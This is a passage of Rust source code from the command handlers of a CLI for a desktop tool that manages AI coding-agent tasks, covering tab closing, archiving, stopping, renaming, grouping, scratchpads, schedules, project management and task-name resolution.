) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    // AnyStripTab, unlike every other tab-targeting verb: closing is not
    // driving, and `termic tab --shell` can OPEN a shell tab, so refusing
    // to close one would leave exactly the litter this verb is for.
    let rt = match resolve_tab_selector_with(host, &t, tab, TabReach::AnyStripTab) {
        Ok(rt) => rt,
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    // The default tab is what every UNQUALIFIED send/wait/attach/logs
    // resolves to, so closing it silently changes what the caller's other
    // commands are talking to. Guarded regardless of whether its agent is
    // still live: an exited default tab is still the resolution target,
    // and it is DURABLE (the task brings it back on reopen), so "it looked
    // dead" is not evidence that closing it is free.
    if rt.is_default && !yes {
        return Reply::err(
            id,
            ErrorCode::Unsupported,
            format!(
                "tab {} is this task's default tab, the one an unqualified `send`/`wait`/`attach` resolves to; pass --yes to close it anyway",
                rt.id
            ),
        );
    }
    host.notify_tab_detach(&t.id, &rt.id, "closed");
    // Closing the LAST strip tab puts the whole task to sleep: the
    // webview unmounts its TaskView, which takes the aux shell and any
    // split-pane agent down with it. Those carry their own attach
    // sessions and are NOT covered by the per-tab notify above, so they
    // would get a bare disconnect. Tell the task at large in that one
    // case, the same reason archive does it unconditionally.
    if rt.strip_len == 1 {
        host.notify_detach(&t.id, "closed");
    }
    // The webview drops the tab FIRST, and only then does anything die.
    //
    // The reverse (stop the PTY, then close) leaves TerminalPane MOUNTED
    // over a dying agent, and its exit handler treats that as the agent
    // quitting on its own: it raises an "agent exited" attention (a
    // desktop notification, since a CLI caller is by definition not
    // watching), and inside RESUME_FAILURE_MS of a resume it takes the
    // failed-resume branch and clears the tab's session id on disk. That
    // last one is perverse, it destroys exactly the session pointer a
    // graceful stop is meant to protect. Dropping the tab first unmounts
    // the pane, so the exit is nobody's business, which is precisely why
    // the GUI's close button has never had the problem.
    let value = match host.rpc(
        "close_tab",
        serde_json::json!({ "taskId": t.id, "tabId": rt.id }),
        CLOSE_TAB_TIMEOUT,
    ) {
        Ok(v) => v,
        Err(e) => {
            let (code, msg) = parse_tab_close_error(&e);
            return Reply::err(id, code, msg);
        }
    };
    // The webview's own kill is fire-and-forget, so sweep after it: this
    // is what makes termination a GUARANTEE rather than a hope by the
    // time we report success. Normally finds nothing (the pane's unmount
    // already killed it), and only agent tabs carry the PtyRole it
    // resolves, so for the rest the webview's report below is the only
    // account of whether a process was running.
    let killed = host.stop_tab_ptys(&t.id, &rt.id);
    let webview_killed = value.get("killedPty").and_then(|v| v.as_bool()).unwrap_or(false);
    Reply::ok(
        id,
        ReplyData::TabClose(proto::TabCloseData {
            task_id: t.id,
            tab_id: rt.id,
            cli: rt.cli,
            title: rt.title,
            tab_kind: rt.kind,
            was_default: rt.is_default,
            killed_pty: killed > 0 || webview_killed,
        }),
    )
}

// ───────────────────────────── archive ───────────────────────────────

fn handle_archive(id: &str, host: &dyn CliHost, task: &str, project: Option<&str>) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_by_name(&projects, &tasks, task, project) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    archive_resolved(id, host, &projects, t, false)
}

/// `skip_scripts`: a caged caller's archive, which must not run the
/// project's archive script (uncaged, and agent-written in such a task).
fn archive_resolved(id: &str, host: &dyn CliHost, projects: &[Project], t: Task, skip_scripts: bool) -> Reply {
    let project_name = projects
        .iter()
        .find(|p| p.id == t.project_id)
        .map(|p| p.name.clone())
        .unwrap_or_else(|| t.project_id.clone());
    // Kill the task's live PTYs FIRST: removing a worktree under a live
    // agent is undefined (docs/plans/cli.md; the GUI's archive copy
    // already promises termination, the CLI actually delivers it).
    // Attached clients get the in-band reason before the SIGKILL turns
    // their stream into a bare disconnect.
    host.notify_detach(&t.id, "archived");
    let killed = host.kill_task_ptys(&t.id);
    if let Err(e) = host.rpc(
        "archive_task",
        serde_json::json!({ "taskId": t.id, "skipScripts": skip_scripts }),
        ARCHIVE_TIMEOUT,
    ) {
        return Reply::err(id, ErrorCode::Internal, format!("archive failed ({e})"));
    }
    Reply::ok(
        id,
        ReplyData::Archive(proto::ArchiveData {
            task_id: t.id,
            name: t.name,
            project: project_name,
            killed_agents: killed,
        }),
    )
}

// ───────────────────────────── stop ──────────────────────────────────

/// End a task's agent and keep the task (worktree, session, tabs): sending
/// to it or opening it starts the agent again. A phone's Stop.
fn handle_stop(id: &str, host: &dyn CliHost, task: &str, project: Option<&str>) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_by_name(&projects, &tasks, task, project) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let project_name = projects.iter().find(|p| p.id == t.project_id).map(|p| p.name.clone()).unwrap_or_else(|| t.project_id.clone());
    // A server's agent is the server's to end: a desktop that has not opened
    // the task holds no terminal for it, and answered "stopped" to nothing.
    let mut on_server = 0;
    if let Some(server) = projects.iter().find(|p| p.id == t.project_id).and_then(|p| p.server.as_deref()) {
        match crate::server_projects::stop_task(server, &t.id) {
            Ok(n) => on_server = n,
            Err(e) => return Reply::err(id, ErrorCode::Internal, e),
        }
    }
    host.notify_detach(&t.id, "stopped");
    let stopped = host.kill_task_ptys(&t.id).max(on_server);
    // Then the webview's own Stop (unmount, clear the tabs), so a task open
    // here does not sit on an exited banner and read as running. After the
    // kill, which counts what it stopped (the unmount kills PTYs too).
    let _ = host.rpc("stop_task", serde_json::json!({ "taskId": t.id }), Duration::from_secs(5));
    Reply::ok(id, ReplyData::Stop(proto::StopData { task_id: t.id, name: t.name, project: project_name, stopped_agents: stopped }))
}

// ───────────────────────────── rename ────────────────────────────────

/// Rename a task's display label. The branch and worktree directory are
/// untouched (pushed branches and live PTY cwds reference them). Routed
/// through the webview rename_task RPC so the sidebar updates live; the
/// webview's task_rename re-checks the duplicate, this pre-check exists
/// to pin the Conflict error code (an RPC failure surfaces as Internal).
fn handle_rename(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
    name: &str,
) -> Reply {
    let new_name = name.trim();
    if new_name.is_empty() {
        return Reply::err(id, ErrorCode::BadRequest, "name cannot be empty");
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    if let Some(dup) = crate::task_name_conflict(&tasks, &t.project_id, new_name, Some(&t.id)) {
        return Reply::err(
            id,
            ErrorCode::Conflict,
            format!("task {} already exists", qualified(&projects, dup)),
        );
    }
    if let Err(e) = host.rpc(
        "rename_task",
        serde_json::json!({ "taskId": t.id, "name": new_name }),
        PROJECT_RPC_TIMEOUT,
    ) {
        return Reply::err(id, ErrorCode::Internal, format!("rename failed ({e})"));
    }
    // Re-read from disk so the reply reflects what was persisted, not
    // what we asked for (task_rename trims; a racing write loses cleanly).
    let (projects, tasks) = host.projects_tasks();
    let renamed = match tasks.iter().find(|w| w.id == t.id) {
        Some(w) => summarize(w, &projects, &tasks, None, None),
        None => {
            return Reply::err(
                id,
                ErrorCode::Internal,
                "task disappeared during rename",
            )
        }
    };
    Reply::ok(
        id,
        ReplyData::Rename(proto::RenameData { task: renamed, old_name: t.name }),
    )
}

/// `pin`: pin or unpin a task, as the sidebar row's Pin does. Through the
/// webview (`pin_task`) like rename, so the store the sidebar draws from
/// changes with the file and the row moves at once.
fn handle_pin(id: &str, host: &dyn CliHost, task: Option<&str>, project: Option<&str>, cwd: Option<&str>, pinned: bool) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    if let Err(e) = host.rpc("pin_task", serde_json::json!({ "taskId": t.id, "pinned": pinned }), PROJECT_RPC_TIMEOUT) {
        return Reply::err(id, ErrorCode::Internal, format!("pin failed ({e})"));
    }
    let (projects, tasks) = host.projects_tasks();
    match tasks.iter().find(|w| w.id == t.id) {
        Some(w) => Reply::ok(id, ReplyData::Pin(proto::PinData { task: summarize(w, &projects, &tasks, None, None), pinned })),
        None => Reply::err(id, ErrorCode::Internal, "task disappeared during pin"),
    }
}

/// `move` (v30): reorder a task in its project's sidebar list. Both tasks are
/// resolved here (names, ids, project/name); the webview owns the order and
/// the group rules (`move_task`, src/lib/taskMove.ts), as a drop does.
#[allow(clippy::too_many_arguments)]
fn handle_move(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
    before: Option<&str>,
    after: Option<&str>,
    edge: Option<&str>,
) -> Reply {
    let given = [before.is_some(), after.is_some(), edge.is_some()].iter().filter(|b| **b).count();
    if given != 1 {
        return Reply::err(id, ErrorCode::BadRequest, "pass exactly one of --before, --after, --top or --bottom");
    }
    if let Some(e) = edge {
        if e != "top" && e != "bottom" {
            return Reply::err(id, ErrorCode::BadRequest, format!("edge must be top or bottom, not \"{e}\""));
        }
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let mut params = serde_json::json!({ "taskId": t.id });
    for (key, sel) in [("before", before), ("after", after)] {
        let Some(sel) = sel else { continue };
        // The target is looked up in the moving task's project, so a bare
        // name never lands on a same-named task elsewhere.
        let in_project = tasks.iter().filter(|w| w.project_id == t.project_id).cloned().collect::<Vec<_>>();
        let target = match resolve_task_arg(&projects, &in_project, Some(sel), None, None) {
            Ok(w) => w.clone(),
            Err(_) => return Reply::err(id, ErrorCode::NotFound, format!("no task \"{sel}\" in the same project as {}", t.name)),
        };
        params[key] = serde_json::json!(target.id);
    }
    if let Some(e) = edge {
        params["edge"] = serde_json::json!(e);
    }
    let value = match host.rpc("move_task", params, PROJECT_RPC_TIMEOUT) {
        Ok(v) => v,
        Err(e) => {
            return match e.split_once("cli_move:refused: ") {
                Some((_, why)) => Reply::err(id, ErrorCode::BadRequest, why),
                None => Reply::err(id, ErrorCode::Internal, format!("move failed ({e})")),
            };
        }
    };
    let n = |k: &str| value.get(k).and_then(|v| v.as_u64()).unwrap_or(0) as u32;
    let (projects, tasks) = host.projects_tasks();
    match tasks.iter().find(|w| w.id == t.id) {
        Some(w) => Reply::ok(
            id,
            ReplyData::Move(proto::MoveData { task: summarize(w, &projects, &tasks, None, None), position: n("position"), of: n("of") }),
        ),
        None => Reply::err(id, ErrorCode::Internal, "task disappeared during move"),
    }
}

/// `group`: report, or rename / recolour, the task's sidebar task group. The
/// write goes through the webview (`set_task_group`) for the same reason
/// rename does: the store it lands in is the one the sidebar draws from, and
/// founding a group needs the webview's colour pick.
fn handle_group(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
    name: Option<&str>,
    color: Option<&str>,
    caller_task: Option<&str>,
    join: Option<&str>,
    leave: bool,
) -> Reply {
    // A move is its own call: renaming or recolouring at the same time would
    // leave it unclear which group the name was meant for.
    if (join.is_some() || leave) && (name.is_some() || color.is_some()) {
        return Reply::err(id, ErrorCode::BadRequest, "--join and --leave move the task; name or colour its group in a separate call");
    }
    if join.is_some() && leave {
        return Reply::err(id, ErrorCode::BadRequest, "pass --join or --leave, not both");
    }
    if let Some(c) = color {
        if !GROUP_COLORS.contains(&c) {
            return Reply::err(
                id,
                ErrorCode::BadRequest,
                format!("unknown colour \"{c}\" (one of {})", GROUP_COLORS.join(", ")),
            );
        }
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    if join.is_some() || leave {
        if t.archived {
            return Reply::err(id, ErrorCode::BadRequest, format!("task {} is archived", t.name));
        }
        let params = if let Some(target) = join {
            // Resolved like any task argument, inside the moving task's own
            // project: a group lives in one project's list.
            let own = projects.iter().find(|p| p.id == t.project_id).map(|p| p.name.clone());
            let other = match resolve_task_arg(&projects, &tasks, Some(target), None, None)
                .or_else(|_| resolve_task_arg(&projects, &tasks, Some(target), own.as_deref(), None))
            {
                Ok(o) => o.clone(),
                Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
            };
            if other.id == t.id {
                return Reply::err(id, ErrorCode::BadRequest, "a task cannot join its own group; name another task");
            }
            if other.archived {
                return Reply::err(id, ErrorCode::BadRequest, format!("task {} is archived", other.name));
            }
            if other.project_id != t.project_id {
                return Reply::err(
                    id,
                    ErrorCode::BadRequest,
                    format!("{} is in another project; a group holds tasks of one project", qualified(&projects, &other)),
                );
            }
            serde_json::json!({ "taskId": t.id, "join": other.id })
        } else if t.group.is_none() {
            // Already out: nothing to write, the report below says so.
            serde_json::Value::Null
        } else {
            serde_json::json!({ "taskId": t.id, "leave": true })
        };
        if !params.is_null() {
            if let Err(e) = host.rpc("set_task_group", params, PROJECT_RPC_TIMEOUT) {
                return Reply::err(id, ErrorCode::Internal, format!("updating the group failed ({e})"));
            }
        }
    } else if name.is_some() || color.is_some() {
        if t.archived {
            return Reply::err(id, ErrorCode::BadRequest, format!("task {} is archived", t.name));
        }
        // Absent keys mean "leave as is"; `name: ""` means "follow the lead".
        // Joining an EXISTING group by its name is for a caller with no task
        // of its own: one outside Termic has no parent for its tasks to group
        // under, so a shared name is the only way it can say "these belong
        // together". An agent inside a task has that parent. For it, a name
        // that happens to match another group's label (two orchestrators both
        // calling their batch "Review", or a group still following a lead
        // task of that name) used to merge its task into that agent's group,
        // and everything it launched afterwards followed. A caller id that is
        // not a live task here (a stale env from another data dir) counts as
        // no caller, the same rule `new` applies to a parent.
        let inside = caller_task.is_some_and(|c| tasks.iter().any(|x| x.id == c && !x.archived));
        let mut params = serde_json::json!({ "taskId": t.id, "joinByName": !inside });
        if let Some(n) = name {
            params["name"] = serde_json::Value::String(n.trim().to_string());
        }
        if let Some(c) = color {
            params["color"] = serde_json::Value::String(c.to_string());
        }
        if let Err(e) = host.rpc("set_task_group", params, PROJECT_RPC_TIMEOUT) {
            return Reply::err(id, ErrorCode::Internal, format!("updating the group failed ({e})"));
        }
    }
    // Re-read from disk: the reply reports what was persisted.
    let (projects, tasks) = host.projects_tasks();
    let Some(now) = tasks.iter().find(|w| w.id == t.id) else {
        return Reply::err(id, ErrorCode::Internal, "task disappeared while updating its group");
    };
    Reply::ok(
        id,
        ReplyData::Group(proto::GroupData {
            task: qualified(&projects, now),
            group: group_info(now, &projects, &tasks, true),
        }),
    )
}

// ───────────────────────────── run scripts ───────────────────────────

/// `run`: the task's run (or setup) script in its Run tab. The webview owns
/// it because the tab IS the run: the app's Run button, the sidebar's play
/// button and this verb all go through one launch path (`lib/runTabs.ts`),
/// so the user sees an agent's dev server where they would see their own.
#[allow(clippy::too_many_arguments)]
fn handle_run(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
    setup: bool,
    stop: bool,
    status: bool,
    member: Option<&str>,
    script: Option<&str>,
) -> Reply {
    if stop && status {
        return Reply::err(id, ErrorCode::BadRequest, "--stop and --status are separate calls");
    }
    if script.is_some() && (setup || member.is_some()) {
        return Reply::err(id, ErrorCode::BadRequest, "--script names one run command: not with --setup or --member");
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    if t.archived {
        return Reply::err(id, ErrorCode::BadRequest, format!("task {} is archived", t.name));
    }
    let params = serde_json::json!({
        "taskId": t.id,
        "which": if setup { "setup" } else { "run" },
        "action": if stop { "stop" } else if status { "status" } else { "start" },
        "member": member,
        "script": script,
    });
    let value = match host.rpc("run_script", params, PROJECT_RPC_TIMEOUT) {
        Ok(v) => v,
        Err(e) => return Reply::err(id, ErrorCode::BadRequest, &e),
    };
    let mut data: proto::RunData = match serde_json::from_value(value) {
        Ok(d) => d,
        Err(e) => return Reply::err(id, ErrorCode::Internal, format!("bad run reply from webview: {e}")),
    };
    data.task = qualified(&projects, &t);
    Reply::ok(id, ReplyData::Run(data))
}

// ───────────────────────────── scratchpads ───────────────────────────

/// Every pad verb: resolve the task here (the same rules every task verb
/// follows), then hand the op to the webview. The webview owns pads because
/// an OPEN pad's truth is its editor buffer, not the file behind it: a write
/// has to land in that buffer to show live, and a read has to see typing
/// that has not been flushed yet.
fn handle_pad(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    scope: Option<&str>,
    cwd: Option<&str>,
    mut op: serde_json::Value,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let target_id = if scope == Some("global") {
        "global".to_string()
    } else if scope == Some("profile") {
        let t = resolve_task_arg(&projects, &tasks, task, project, cwd).ok();
        match t.map(|task_ref| task_ref.profile.clone()).unwrap_or_default() {
            crate::ProfileId::Root => "profile_root".to_string(),
            crate::ProfileId::Slug(slug) => format!("profile_{slug}"),
        }
    } else if scope == Some("project") {
        let p = if let Some(pname) = project {
            let Some(p) = find_project(&projects, pname) else {
                return Reply::err(id, ErrorCode::NotFound, format!("no project named \"{pname}\""));
            };
            p.clone()
        } else {
            match resolve_project_for_new(&projects, &tasks, host, cwd) {
                Ok(p) => p.clone(),
                Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
            }
        };
        format!("project_{}", p.id)
    } else if scope.is_none() || scope == Some("task") {
        let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
            Ok(t) => t.clone(),
            Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
        };
        if t.archived {
            return Reply::err(id, ErrorCode::BadRequest, format!("task {} is archived", t.name));
        }
        t.id.clone()
    } else {
        let s = scope.unwrap();
        return Reply::err(
            id,
            ErrorCode::BadRequest,
            format!("unknown scratchpad scope \"{s}\"; expected 'task', 'project', 'profile', or 'global'"),
        );
    };
    op["taskId"] = serde_json::Value::String(target_id.clone());
    if let Some(s) = scope {
        op["scope"] = serde_json::Value::String(s.to_string());
    }
    let value = match host.rpc("pad", op, PROJECT_RPC_TIMEOUT) {
        Ok(v) => v,
        // The webview's message names the problem (unknown pad, a title two
        // pads share), so it passes through as a bad request.
        Err(e) => return Reply::err(id, ErrorCode::BadRequest, &e),
    };
    let pads: Vec<proto::PadInfo> = value
        .get("pads")
        .and_then(|p| serde_json::from_value(p.clone()).ok())
        .unwrap_or_default();
    // Reply lines cap at MAX_LINE_BYTES post-escape, as for prompt bodies.
    // No marker text in the content: it pipes into agents.
    let (content, truncated) = match value.get("content").and_then(|c| c.as_str()) {
        Some(c) => {
            const PAD_BUDGET: usize = 850 * 1024;
            let (kept, cut) = proto::json_budget_prefix(c, PAD_BUDGET);
            (Some(kept.to_string()), cut)
        }
        None => (None, false),
    };
    let pads = pads
        .into_iter()
        .map(|p| proto::PadInfo { title: clip_title(&p.title), ..p })
        .collect();
    Reply::ok(id, ReplyData::Pad(proto::PadData { task_id: target_id, pads, content, truncated }))
}

fn handle_schedule(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
    mut op: serde_json::Value,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let is_list = op.get("op").and_then(|v| v.as_str()) == Some("list");
    if is_list {
        if let Some(name) = project {
            let Some(p) = find_project(&projects, name) else {
                return Reply::err(id, ErrorCode::NotFound, format!("no project named \"{name}\""));
            };
            op["projectId"] = serde_json::Value::String(p.id.clone());
        }
    } else {
        let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
            Ok(t) => t.clone(),
            Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
        };
        if t.archived {
            return Reply::err(id, ErrorCode::BadRequest, format!("task {} is archived", t.name));
        }
        op["taskId"] = serde_json::Value::String(t.id.clone());
    }

    let value = match host.rpc("schedule", op, PROJECT_RPC_TIMEOUT) {
        Ok(v) => v,
        Err(e) => return Reply::err(id, ErrorCode::BadRequest, &e),
    };

    let schedule_data: proto::ScheduleData = match serde_json::from_value(value) {
        Ok(d) => d,
        Err(e) => return Reply::err(id, ErrorCode::Internal, format!("bad schedule reply from webview: {e}")),
    };

    Reply::ok(id, ReplyData::Schedule(schedule_data))
}

// ───────────────────────────── projects ──────────────────────────────

fn project_info(p: &Project, tasks: &[Task]) -> proto::ProjectInfo {
    let multi = p.project_type == crate::ProjectType::Multi;
    let profile = crate::profile_registry().profile_of(&p.profile).map(|x| x.slug.clone());
    let server = p.server.as_ref().map(|id| crate::remote_client::server_name(id));
    proto::ProjectInfo {
        id: p.id.clone(),
        name: p.name.clone(),
        root_path: p.root_path.clone(),
        tasks: tasks.iter().filter(|t| !t.archived && t.project_id == p.id).count() as u32,
        default_agent: p.default_cli.clone(),
        project_type: if multi { "multi" } else { "single" }.into(),
        members: if multi {
            p.members
                .iter()
                .map(|m| proto::ProjectMemberInfo {
                    name: m.name.clone(),
                    root_path: m.root_path.clone(),
                    non_git: m.non_git,
                    base_branch: m.base_branch.clone(),
                })
                .collect()
        } else {
            Vec::new()
        },
        profile,
        server,
        non_git: p.non_git && !multi,
    }
}

fn handle_project_list(id: &str, host: &dyn CliHost) -> Reply {
    let (mut projects, tasks) = host.projects_tasks();
    projects.sort_by(|a, b| a.name.cmp(&b.name));
    let projects = projects.iter().map(|p| project_info(p, &tasks)).collect();
    Reply::ok(id, ReplyData::ProjectList(proto::ProjectListData { projects }))
}

fn handle_project_add(id: &str, host: &dyn CliHost, path: &str, non_git: bool) -> Reply {
    let value = match host.rpc(
        "project_add",
        serde_json::json!({ "path": path, "nonGit": non_git }),
        PROJECT_RPC_TIMEOUT,
    ) {
        Ok(v) => v,
        // Idempotency is part of the help contract ("0 registered, or
        // already registered"): agents defensively add before creating,
        // and a healthy re-add must not read as failure. The substring
        // is marked load-bearing at its lib.rs origin.
        Err(e) if e.contains("project already added") => {
            let (projects, tasks) = host.projects_tasks();
            let canon_path = crate::canon_str(path);
            if let Some(p) = projects.iter().find(|p| crate::canon_str(&p.root_path) == canon_path) {
                return Reply::ok(
                    id,
                    ReplyData::ProjectAdd(proto::ProjectAddData {
                        project: project_info(p, &tasks),
                    }),
                );
            }
            return Reply::err(id, ErrorCode::Internal, format!("could not add the project ({e})"));
        }
        // The backend's non-git message describes the GUI confirmation
        // dialog; the CLI's version of that confirmation is a flag.
        Err(e) if !non_git && e.contains("not a git repo") => {
            return Reply::err(
                id,
                ErrorCode::BadRequest,
                format!("{path} is not a git repository. Pass --non-git to register it as a plain folder."),
            );
        }
        Err(e) => return Reply::err(id, ErrorCode::Internal, format!("could not add the project ({e})")),
    };
    let project_id = value.get("projectId").and_then(|v| v.as_str()).unwrap_or_default();
    let (projects, tasks) = host.projects_tasks();
    let Some(p) = projects.iter().find(|p| p.id == project_id) else {
        return Reply::err(id, ErrorCode::Internal, "the project was added but could not be read back");
    };
    Reply::ok(
        id,
        ReplyData::ProjectAdd(proto::ProjectAddData { project: project_info(p, &tasks) }),
    )
}

fn handle_project_remove(id: &str, host: &dyn CliHost, name: &str) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let Some(p) = find_project(&projects, name) else {
        return Reply::err(id, ErrorCode::NotFound, format!("no project named \"{name}\""));
    };
    let removed_tasks =
        tasks.iter().filter(|t| !t.archived && t.project_id == p.id).count() as u32;
    // Every live agent in the project dies with it; same rule as
    // archive (never remove a worktree under a live PTY).
    for t in tasks.iter().filter(|t| !t.archived && t.project_id == p.id) {
        host.notify_detach(&t.id, "archived");
        host.kill_task_ptys(&t.id);
    }
    if let Err(e) = host.rpc(
        "project_remove",
        serde_json::json!({ "projectId": p.id }),
        ARCHIVE_TIMEOUT,
    ) {
        return Reply::err(id, ErrorCode::Internal, format!("could not remove the project ({e})"));
    }
    Reply::ok(
        id,
        ReplyData::ProjectRemove(proto::ProjectRemoveData {
            name: p.name.clone(),
            removed_tasks,
        }),
    )
}

fn summarize(
    task: &Task,
    projects: &[Project],
    tasks: &[Task],
    states: Option<&HashMap<String, WorkStateInfo>>,
    diff: Option<proto::DiffStat>,
) -> proto::TaskSummary {
    let project = projects
        .iter()
        .find(|p| p.id == task.project_id)
        .map(|p| p.name.clone())
        .unwrap_or_else(|| task.project_id.clone());
    // The COUNT is the part a task the UI has not loaded cannot answer:
    // its tabs live on disk and nothing has materialised them, so zero
    // would be a fabrication where absent reads as unknown. The STATE is
    // answerable either way, because a task nobody has opened has no live
    // agent by construction, and blanking it too would turn a correct
    // "inactive" into `status`'s "unknown (Termic UI did not answer)":
    // a specific, wrong diagnosis pointing at a UI that answered fine.
    let info = states.and_then(|m| m.get(&task.id));
    proto::TaskSummary {
        // Filled from the UI's snapshot by the callers that have one
        // (`with_cached_props`); a summary on its own knows no tab state.
        props: Vec::new(),
        id: task.id.clone(),
        name: task.name.clone(),
        project,
        agent: task.cli.clone(),
        agent_args: task.agent_args.clone(),
        branch: task.branch.clone(),
        base_branch: task.base_branch.clone(),
        path: task.path.clone(),
        is_main_checkout: task.is_main_checkout,
        created: task.created.clone(),
        work_state: info.map(|i| i.state.clone()),
        open_tabs: info.filter(|i| i.hydrated).map(|i| i.tabs),
        diff,
        group: group_info(task, projects, tasks, false),
        spawned_by: task
            .spawned_by
            .as_deref()
            .and_then(|pid| tasks.iter().find(|t| t.id == pid))
            .map(|t| qualified(projects, t)),
        spawned_by_tab: task.spawned_by_tab.clone(),
        org: None,
        session: None,
        yolo: false,
    }
}

/// `task`'s group as callers see it: the label resolved the way the sidebar
/// resolves it (own name, else the lead task's live name), and, when asked,
/// the live members lead first.
fn group_info(task: &Task, projects: &[Project], tasks: &[Task], with_members: bool) -> Option<proto::TaskGroupInfo> {
    let g = task.group.as_ref()?;
    let own = g.name.as_deref().map(str::trim).filter(|n| !n.is_empty());
    let name = own
        .map(str::to_string)
        .or_else(|| tasks.iter().find(|t| t.id == g.id).map(|t| t.name.clone()))
        .unwrap_or_else(|| "Task group".into());
    let members = if with_members {
        let mut live: Vec<&Task> = tasks
            .iter()
            .filter(|t| !t.archived && t.group.as_ref().is_some_and(|m| m.id == g.id))
            .collect();
        live.sort_by_key(|t| t.id != g.id); // lead first, the rest in list order
        live.into_iter().map(|t| qualified(projects, t)).collect()
    } else {
        Vec::new()
    };
    Some(proto::TaskGroupInfo { id: g.id.clone(), name, named: own.is_some(), color: g.color.clone(), members })
}

fn sandbox_mode_str(task: &Task) -> String {
    serde_json::to_value(task.effective_sandbox_mode())
        .ok()
        .and_then(|v| v.as_str().map(str::to_string))
        .unwrap_or_else(|| "off".into())
}

// ───────────────────────────── resolution ────────────────────────────

fn find_project<'a>(projects: &'a [Project], name: &str) -> Option<&'a Project> {
    projects
        .iter()
        .find(|p| p.name.eq_ignore_ascii_case(name))
        .or_else(|| projects.iter().find(|p| p.id == name))
}

fn qualified(projects: &[Project], task: &Task) -> String {
    let p = projects
        .iter()
        .find(|p| p.id == task.project_id)
        .map(|p| p.name.as_str())
        .unwrap_or("?");
    format!("{p}/{}", task.name)
}

/// Resolve a task from an optional name, falling back to the caller's
/// cwd (worktree first, then main-checkout prefix), the same rule
/// `open` uses. Verbs that read or wait go through this, and so does
/// `rename` (by design: an agent retitling its OWN task is the GH #153
/// use case, and a rename is cheap to undo); destructive verbs
/// (archive, apply) deliberately require the explicit name.
pub(crate) fn resolve_task_arg<'a>(
    projects: &[Project],
    tasks: &'a [Task],
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
) -> Result<&'a Task, proto::ErrorBody> {
    if let Some(name) = task {
        return resolve_by_name(projects, tasks, name, project);
    }
    // clap guards this in the shipped CLI (requires = "task"); the wire
    // guard keeps a hand-rolled client from silently having its
    // --project ignored on the cwd path.
    if project.is_some() {
        return Err(proto::ErrorBody {
            code: ErrorCode::BadRequest,
            message: "--project requires a task name".into(),
            data: None,
        });
    }
    let not_here = || proto::ErrorBody {
        code: ErrorCode::NotFound,
        message: "not inside a task worktree or project checkout; name the task".into(),
        data: None,
    };
    match cwd {
        Some(cwd) => resolve_by_cwd(projects, tasks, cwd)?.ok_or_else(not_here),
        None => Err(not_here()),
    }
}

/// Resolve a task by name, id, or qualified `project/name`; `--project`
/// filters first. A name matching tasks in more than one project errors
/// listing the candidates (docs/plans/cli.md).
///
/// An exact id match wins OUTRIGHT, before any name matching: ids are
/// the authoritative handle (the injected help tells agents to hold the
/// id precisely because names can be renamed or reused), so a task
/// NAMED like another task's id must not shadow it into ambiguity.
pub(crate) fn resolve_by_name<'a>(
    projects: &[Project],
    tasks: &'a [Task],
    raw: &str,
    project: Option<&str>,
) -> Result<&'a Task, proto::ErrorBody> {
    let not_found = |what: &str| proto::ErrorBody {
        code: ErrorCode::NotFound,
        message: what.to_string(),
        data: None,
    };
    let live: Vec<&Task> = tasks.iter().filter(|t| !t.archived).collect();

    let scoped: Vec<&Task> = match project {
        Some(pname) => {
            let Some(p) = find_project(projects, pname) else {
                return Err(not_found(&format!("no project named \"{pname}\"")));
            };
            live.iter().copied().filter(|t| t.project_id == p.id).collect()
        }
        None => live.clone(),
    };

    // Ids first, and alone: ids are unique, so this can never be
    // ambiguous, and a name that happens to equal some task's id must
    // not drag that task into a name-vs-id tie.
    if let Some(t) = scoped.iter().copied().find(|t| t.id == raw) {
        return Ok(t);
    }

